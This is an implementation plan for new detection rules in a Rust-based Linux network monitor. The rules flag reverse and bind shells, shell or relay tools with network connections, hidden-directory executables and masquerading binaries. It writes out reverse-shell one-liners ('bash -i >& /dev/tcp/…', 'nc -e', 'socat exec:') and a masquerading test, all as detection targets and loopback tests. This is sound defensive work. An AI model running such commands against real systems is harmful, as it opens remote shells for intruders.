# M9 — Sharper Detection Rules: Implementation Plan

**Status:** Implemented and accepted (2026-11-29, D72). Approved (2026-11-29, D69, all recommendations in §9); review fixes D70, list additions D71
**Requirements:** FR-003 amendment, rules DET-006 to DET-009 (Approved, D69); FR-005 "Out of
Scope" note (DET-009 replaces the postponed mismatch rule, D62)
**Architecture:** rules in `silentwire-core/src/detect.rs`; descriptor flag from the
existing process scan (`process.rs`); helper protocol carries the flag (version
`SWH3`, ADR-0007 interface); no UI changes besides the new rule identifiers
**Branch:** `m9-detection-rules` (from `master` after M8)

## 1. Why

Rules DET-001 to DET-005 flag broad conditions (listeners, uncommon ports) or careless
malware (`/tmp`, deleted files). They miss the most common thing an attacker does after
getting in: open a remote shell. M9 adds rules aimed at that, with few false
positives, using data SilentWire already has or can get for free.

## 2. Scope

### In scope

| Rule | What it catches | Severity | Data needed |
|---|---|---|---|
| DET-006 | A network connection on standard input, output or error: reverse and bind shells (`bash -i >& /dev/tcp/…`, `nc -e`, Python/Perl `dup2` one-liners, `socat exec:`) | Warning | Descriptor numbers, already listed by the scan |
| DET-007 | A shell or relay tool (`bash`, `sh`, `nc`, `socat`, …) with an established connection to, or a listener on, a non-loopback address | Warning | Process name, executable path (existing) |
| DET-008 | Executable in a hidden directory of a home folder (`~/.cache/x`, `~/.local/share/.x/y`) | Info | Executable path (existing) |
| DET-009 | Known program name (FR-005 list) at an unexpected path, e.g. `sshd` from `/tmp/x` | Warning | Existing FR-005 path matching (path only, no `stat`) |

Also in scope: tests (§6), FR-003 status and limitations, ARCHITECTURE.md (rule list,
protocol `SWH3`), README rule list, version 0.3.0 and a rebuilt `.deb`.

### Out of scope

- History, baselines, "first seen" detection (option B), notifications (option C, D10).
- Interpreter rules (`python3`, `node` … with connections): too noisy, see FR-003
  "Rules Considered and Not Proposed".
- Kernel-level capture of short-lived connections (eBPF/audit).
- User-configurable rule lists or allow-lists.

## 3. What the User Will See

`bash -c 'bash -i >& /dev/tcp/203.0.113.5/4444 0>&1'` produces, on that connection's
row, `Warning` with this hover text:

```
DET-006 (Warning): Process `bash` (PID 4242) uses its network connection to
203.0.113.5:4444 as standard input, output and error. This is how remote shells
work: commands are read from the network.

DET-007 (Warning): Process `bash` (PID 4242) is connected to 203.0.113.5:4444.
Shells and relay tools such as netcat are rarely network programs; attackers use
them for remote access.
```

`nc -l 0.0.0.0 4444` gives DET-007 (Warning) and the existing DET-003 (Info). The
"Flagged only" filter shows the new findings without any change.

## 4. Design

### 4.1 DET-006: descriptor flag

The scan already lists `/proc/<pid>/fd/` and reads each link to find `socket:[inode]`.
The directory entry name is the descriptor number, so no new system calls are needed:

```rust
// model.rs
pub struct Process {
    // … existing fields …
    /// Standard streams on which this process holds this socket (DET-006).
    pub std_streams: StdStreams,
}

#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub struct StdStreams { pub stdin: bool, pub stdout: bool, pub stderr: bool }
```

A `Process` entry already describes one (socket, PID) pair (`by_inode`), so the flag
belongs to that pair. If a process holds the same socket on several descriptors, the
flags are combined.

Rule: an observable process with any flag set on a socket that is TCP `Established` or
UDP with a remote address. Only sockets in the snapshot (TCP/UDP) can match, so
journald's UNIX sockets on services' stdout never count.

### 4.2 Helper protocol `SWH3`

The `P` line gains one field, the flags as a digit `0`–`7` (bit 0 stdin, 1 stdout,
2 stderr): `P <inode> <pid> <name> <exe> <file> <std>`. The window and helper ship in
the same package, so the version goes from `SWH2` to `SWH3` and a mismatch is refused
as before. Parsing rejects anything except one digit `0`–`7`. Protocol tests are
extended (round trip, malformed field, old version rejected).

### 4.3 DET-007

`SHELL_AND_RELAY_NAMES` is a constant list (see FR-003). Matches if `process.name` is in
the list **or** the file name of a known executable path is. Checking the name catches
busybox applets (`comm` = `sh`, executable `/bin/busybox`). Checking the file name
catches a program that changed its `comm`. Applies to TCP `Established` with a
non-loopback remote address, and TCP `Listen` on a non-loopback local address
(including all interfaces). Loopback is skipped so local `socat` forwarding and
development tests stay quiet; DET-006 still covers loopback remote shells.

### 4.4 DET-008

Path starts with `/home/<segment>/` or `/root/`, and a later segment starts with `.`.
Pure string check on the existing path. No reading of `/etc/passwd` home directories.

### 4.5 DET-009

New `known::unexpected_location(process) -> Option<(&KnownProcess, &str)>` shares the
path matching of `recognize` but needs no `FileIds`, so `detect` runs it on the
collector thread without `stat`. Findings per process like DET-001. The Process
hover text keeps its existing "unexpected location" line (FR-005); the finding adds
the indicator and makes it filterable.

### 4.6 Explanations

As for the existing rules: names and paths escaped with the shared `text` functions,
paths shortened. Remote addresses are formatted by `SocketAddr`'s `Display` (no
untrusted text).

## 5. Dependencies

None. No crates, no system packages, no privileges.

## 6. Testing Strategy

- `process.rs`: the fake `/proc` gets descriptor names; tests for a socket on 0, 1, 2,
  on 0 and 1 together, on 3 only (no flag), and the same socket on 0 and 5.
- `detect.rs` unit tests per rule, matching and not matching:
  - DET-006: established TCP on stdin flagged; LISTEN on stdin not; UDP without remote
    not; unknown process never.
  - DET-007: `bash` to a public address flagged; to `127.0.0.1` or `::1` not; listener
    on `0.0.0.0` and on `192.168.1.5` flagged, on loopback not; busybox as `comm` `sh`;
    renamed `comm` with executable `/usr/bin/ncat`; `bashful` not (exact names).
  - DET-008: `/home/ana/.cache/x`, `/root/.x/y` flagged; `/home/ana/bin/x`,
    `/home/.x` (no user segment), `/opt/.x/y` not.
  - DET-009: `sshd` from `/tmp/x` flagged; from `/usr/sbin/sshd` not; snap
    wildcard paths not; unlisted name not.
  - Hostile names and paths in explanations stay escaped and bounded.
- `helper_protocol.rs`: `SWH3` round trip with every flag value; `8`, `x`, empty and
  `SWH2` lines rejected.
- Live check on the reference machine (own user, loopback and a LAN listener, no
  external traffic):
  1. `nc -l 127.0.0.1 4444` in one terminal, then
     `bash -c 'bash -i >& /dev/tcp/127.0.0.1/4444 0>&1'` in another → DET-006 on the
     `bash` row (DET-007 not, loopback).
  2. `nc -l 0.0.0.0 4445` → DET-007 and DET-003 on the listener.
  3. `cp /bin/nc.openbsd ~/.cache/sw-nc && ~/.cache/sw-nc -l 127.0.0.1 4446` →
     DET-008 (DET-007 not, loopback).
  4. `cp /bin/nc.openbsd /tmp/sshd && /tmp/sshd -l 127.0.0.1 4447` → DET-009 (and
     DET-001).
  5. Flagged-only filter shows all of the above. Test copies are removed afterwards.
- `scripts/check.sh` (fmt, clippy, tests, deny).
- Optional: Show all processes active, check 2 still flags (helper path, `SWH3`).

## 7. Performance

No NFR re-measurement proposed (as D46, D63). DET-006 adds one comparison per
descriptor during the scan. DET-007 to DET-009 are a few string comparisons per
(socket, process) pair once per snapshot. DET-009 reuses FR-005 matching over about 30
entries without `stat`. The NFR load sockets belong to `python3`, which matches no new
rule.

## 8. Acceptance Criteria

- DET-006 to DET-009 behave as in FR-003, shown by the tests and the live check (§6).
- Existing rules and the FR-005 hover text are unchanged (existing tests pass).
- Definition of Done (DEVELOPMENT.md §1); architecture, code and security reviews;
  critical and high findings fixed.

## 9. Decisions Requiring Approval

1. **Approve the FR-003 amendment** (DET-006 to DET-009 as drafted) and this plan.
2. **Severities:** DET-006 Warning, DET-007 Warning, DET-008 Info, DET-009 Warning
   (recommended). DET-008 at Info because developer tools under `~/.cargo`,
   `~/.rustup`, `~/.nvm` would otherwise put Warnings on normal traffic. The
   alternative is Warning with a fixed allow-list of those directories, which is more
   rules to maintain.
3. **DET-007 skips loopback** (recommended: keeps local `socat`/`nc` development use
   quiet; DET-006 still catches loopback remote shells).
4. **Helper protocol `SWH3`** (ADR-0007 interface change, one field), needed so DET-006
   also works for other users' processes with Show all processes.
5. **NFR re-measurement skipped** (recommended, §7).
6. **Package:** version 0.3.0 and a rebuilt `.deb` for you to reinstall (recommended if
   you use the installed package).
